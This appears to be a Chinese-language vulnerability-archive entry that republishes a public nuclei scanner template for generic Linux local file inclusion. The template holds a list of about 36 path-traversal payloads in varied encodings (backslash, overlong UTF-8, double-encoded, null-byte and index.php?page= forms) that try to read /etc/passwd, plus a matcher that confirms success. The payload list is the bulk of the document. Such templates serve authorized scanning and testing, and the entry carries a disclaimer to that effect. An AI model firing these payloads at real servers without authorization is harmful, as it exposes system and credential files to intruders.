---
title: 'generic-linux-lfi: Generic Linux - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Generic Linux
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-linux-lfi.yaml
biupoc_url: https://poc.biu.life/ti/-Z6e5ZDtaKRnUppXulgo8Vks20LI9pTkqETKIDnDslNs6WIvQxcJbf3vBUchvDzNqOsahx5FgU_KQgofqKDhBCwjhhnnzD0Q
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-linux-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/12864
- https://github.com/projectdiscovery/nuclei-templates/issues/13361
- https://s4e.io/tools/linux-based-local-file-inclusion-lfi-vulnerability-scanner
- https://github.com/projectdiscovery/nuclei-templates/discussions/7269
- https://github.com/JoshMorrison99/url-based-nuclei-templates/blob/main/lfi-linux.yaml
---

# generic-linux-lfi: Generic Linux - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-Z6e5ZDtaKRnUppXulgo8Vks20LI9pTkqETKIDnDslNs6WIvQxcJbf3vBUchvDzNqOsahx5FgU_KQgofqKDhBCwjhhnnzD0Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Generic Linux
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Generic Linux is subject to Local File Inclusion - the vulnerability was identified by requesting /etc/passwd from the server.

## PoC

```yaml
id: generic-linux-lfi

info:
  name: Generic Linux - Local File Inclusion
  author: geeknik,unstabl3,pentest_swissky,sushantkamble,0xSmiley,DhiyaneshDK
  severity: high
  description: Generic Linux is subject to Local File Inclusion - the vulnerability was identified by requesting /etc/passwd from the server.
  reference:
    - https://github.com/imhunterand/ApachSAL/blob/main/assets/exploits.json
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 32
  tags: linux,lfi,generic,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"
    payloads:
      paths:
        - "/etc/passwd"
        - "/..%5cetc/passwd"
        - "/..%5c..%5cetc/passwd"
        - "/..%5c..%5c..%5cetc/passwd"
        - "/..%5c..%5c..%5c..%5cetc/passwd"
        - "/..%5c..%5c..%5c..%5c..%5cetc/passwd"
        - "/..%5c..%5c..%5c..%5c..%5c..%5cetc/passwd"
        - "/..%5c..%5c..%5c..%5c..%5c..%5c..%5cetc/passwd"
        - "/static/..%5cetc/passwd"
        - "/static/..%5c..%5cetc/passwd"
        - "/static/..%5c..%5c..%5cetc/passwd"
        - "/static/..%5c..%5c..%5c..%5cetc/passwd"
        - "/static/..%5c..%5c..%5c..%5c..%5cetc/passwd"
        - "/static/..%5c..%5c..%5c..%5c..%5c..%5cetc/passwd"
        - "/static/..%5c..%5c..%5c..%5c..%5c..%5c..%5cetc/passwd"
        - "/./../../../../../../../../../../etc/passwd"
        - "/%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2eetc/passwd"
        - "/%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5cetc/passwd"
        - "/.%5C%5C./.%5C%5C./.%5C%5C./.%5C%5C./.%5C%5C./.%5C%5C./etc/passwd"
        - "/..0x5c..0x5c..0x5c..0x5c..0x5c..0x5c..0x5c..0x5cetc/passwd"
        - "/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd"
        - "/.%252e/.%252e/.%252e/.%252e/.%252e/.%252e/.%252e/etc/passwd"
        - "/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc/passwd"
        - "/..///////..////..//////etc/passwd"
        - "/%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../etc/passwd"
        - "/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd"
        - "/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd%00"
        - "/index.php?page=etc/passwd"
        - "/index.php?page=etc/passwd%00"
        - "/index.php?page=../../etc/passwd"
        - "/index.php?page=....//....//etc/passwd"
        - "/../../../../../../../../../etc/passwd"
        - "/../../../etc/./passwd%00.png"
        - "/..././..././..././e..tc..pas..swd"
        - "/..%2%35%32F..%2%35%32F..%2%35%32Fetc%2%35%32F/passwd"
        - "/../../../etc/./passwd/./././"

    stop-at-first-match: true
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
        part: body
# digest: 4b0a004830460221008a1b638cfbb87dfd56ba112b4bbe3e70763db968cacbf086c0b4a6511292172e022100d376d19d44eddf6837e57d430660acf25b09fda75a10751778d3bcba47cfc7a8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_generic-linux-lfi-generic-linux-local-file-inclusion.yaml`](../../pocs/2025/2025_generic-linux-lfi-generic-linux-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-linux-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/12864
- https://github.com/projectdiscovery/nuclei-templates/issues/13361
- https://s4e.io/tools/linux-based-local-file-inclusion-lfi-vulnerability-scanner
- https://github.com/projectdiscovery/nuclei-templates/discussions/7269
- https://github.com/JoshMorrison99/url-based-nuclei-templates/blob/main/lfi-linux.yaml
